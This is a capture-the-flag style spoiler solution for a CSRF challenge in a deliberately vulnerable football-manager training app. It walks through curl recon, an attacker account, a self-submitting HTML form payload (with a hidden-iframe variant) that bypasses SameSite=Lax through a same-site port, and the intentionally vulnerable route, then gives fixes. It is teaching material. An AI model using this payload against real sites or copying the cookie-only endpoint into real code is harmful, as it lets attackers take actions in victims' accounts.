# Signed without reading (`csrf-accept-offer`) — SPOILER

> [!WARNING]
> Spoiler: this is the full solution. Try the in-app hints first.

**Difficulty:** 3★ · **Category:** csrf · **OWASP:** A01:2025 · **CWE:** CWE-352 (Cross-Site Request Forgery)

## Goal

Make a logged-in manager accept your offer by getting them to open a page that is not part of the app. You play both parts: the victim in your browser, the attacker on the command line.

## Walkthrough

Use `127.0.0.1` in every URL, not `localhost`: to a browser those are two different sites, and the attack depends on it. For `npm run dev`, the app is at `http://127.0.0.1:5173` instead of `:3000`.

1. **Victim, in the browser.** Open `http://127.0.0.1:3000`, register a manager, and buy a player on the transfer market. Stay logged in. (If you were logged in since before this challenge existed, log out and in again.)

2. **Recon.** Look at the response of the login or registration request in the network tab:

   ```http
   Set-Cookie: redcard_session=eyJhbGciOi…; Max-Age=86400; Path=/api/offers; Expires=…; HttpOnly; SameSite=Lax
   ```

   The SPA sends its token in an `Authorization` header, which a foreign page can't do. But there is a cookie too, and browsers send cookies by themselves. Its path points at the offers API. Trying the actions there without the header shows that only one of them takes the cookie:

   ```bash
   curl -s -X POST http://127.0.0.1:3000/api/offers/1/reject -H "Cookie: redcard_session=$TOKEN"   # 401
   curl -s -X POST http://127.0.0.1:3000/api/offers/1/accept -H "Cookie: redcard_session=$TOKEN"   # 404: logged in
   ```

3. **Attacker, on the command line.** Register a second manager and offer €1 for the victim's player (its id is in the URL of the player page). The answer contains the offer id:

   ```bash
   B=http://127.0.0.1:3000
   ATT=$(curl -s $B/api/auth/register -H 'Content-Type: application/json' \
     -d '{"username":"smooth_agent","email":"agent@example.test","password":"csrf-csrf-1"}' | jq -r .token)
   curl -s $B/api/offers -H "Authorization: Bearer $ATT" -H 'Content-Type: application/json' \
     -d '{"player_id":<player>,"amount":1}' | jq .id
   ```

4. **Build the trap.** Save this as `index.html` in an empty directory, with the offer id filled in:

   ```html
   <!doctype html>
   <title>Free match tickets!</title>
   <form id="f" method="post" action="http://127.0.0.1:3000/api/offers/<offer>/accept"></form>
   <script>document.getElementById('f').submit()</script>
   ```

   Serve it from **another port** of the same host:

   ```bash
   python3 -m http.server 8000 --bind 127.0.0.1
   ```

5. **Victim again.** In the browser where the victim is logged in, open `http://127.0.0.1:8000/`. The form submits itself, and the browser lands on the JSON of an accepted offer. The star is gone for €1, and the challenge is solved.

A less obvious page would submit the form into a hidden `<iframe>`, so the victim sees nothing at all.

## Why it works

Three things come together. The first is the endpoint, in `apps/api/src/routes/offers.ts`:

```ts
// VULN(csrf-accept-offer)
router.post('/:id/accept', requireAuthOrSessionCookie, async (req, res) => { /* ... */ });
```

It accepts a credential that the browser attaches automatically, and never asks whether the user meant to send the request: no CSRF token, no `Origin` check.

The second is that the request needs nothing a form can't send. A cross-origin `fetch` with a JSON body or an `Authorization` header triggers a CORS preflight, which this API doesn't answer. A plain form post has no preflight, and accepting an offer needs no body. The same-origin policy stops the attacker from *reading* the answer, but the damage is done by then.

The third is `SameSite=Lax`, which looks like it should prevent this. It doesn't, because **same-site is not same-origin**:

| Page that sends the form | Same origin as `http://127.0.0.1:3000`? | Same site? | Cookie sent? |
|---|---|---|---|
| `http://127.0.0.1:3000` | yes | yes | yes |
| `http://127.0.0.1:8000` | **no** (other port) | **yes** | **yes** |
| `http://localhost:8000` | no | no | no |
| `https://evil.example` | no | no | no |

An origin is scheme, host *and port*. A site is the scheme and the registrable domain (or the IP address); the port is not part of it. In production the same gap appears between subdomains: `blog.example.com` and `shop.example.com` are one site. One takeover or one XSS on any of them is enough, and `SameSite` won't notice. Cookies don't know about ports either, so `Path` and `HttpOnly` change nothing here.

The solve fires when an offer was accepted using the cookie alone and the request's `Origin` header names another origin. A script running inside the app (through `stored-xss-player-bio`, for example) has the app's own origin and doesn't count: that is XSS, not CSRF.

## How to fix it

Best here: don't take the cookie. The SPA has no need for it, and a bearer token in a header can't be forged by another page.

```ts
router.post('/:id/accept', requireAuth, async (req, res) => { /* ... */ });
```

If an app does use cookie sessions, protect **every** state-changing request:

- Use a CSRF token (synchroniser token or signed double-submit cookie) that a foreign page can't read.
- Or check where the request comes from: reject it unless `Sec-Fetch-Site` is `same-origin`, falling back to comparing `Origin` with your own origin. Treat `Origin: null` as foreign.
- Keep `SameSite=Lax` or `Strict` as defence in depth, not as the only defence.
- Ask for confirmation, or the password again, for actions that can't be undone.

## References

- CWE-352: Cross-Site Request Forgery: <https://cwe.mitre.org/data/definitions/352.html>
- OWASP Cheat Sheet Series — Cross-Site Request Forgery Prevention: <https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html>
- PortSwigger Web Security Academy — Bypassing SameSite cookie restrictions: <https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions>
- web.dev — "Same-site" and "same-origin": <https://web.dev/articles/same-site-same-origin>
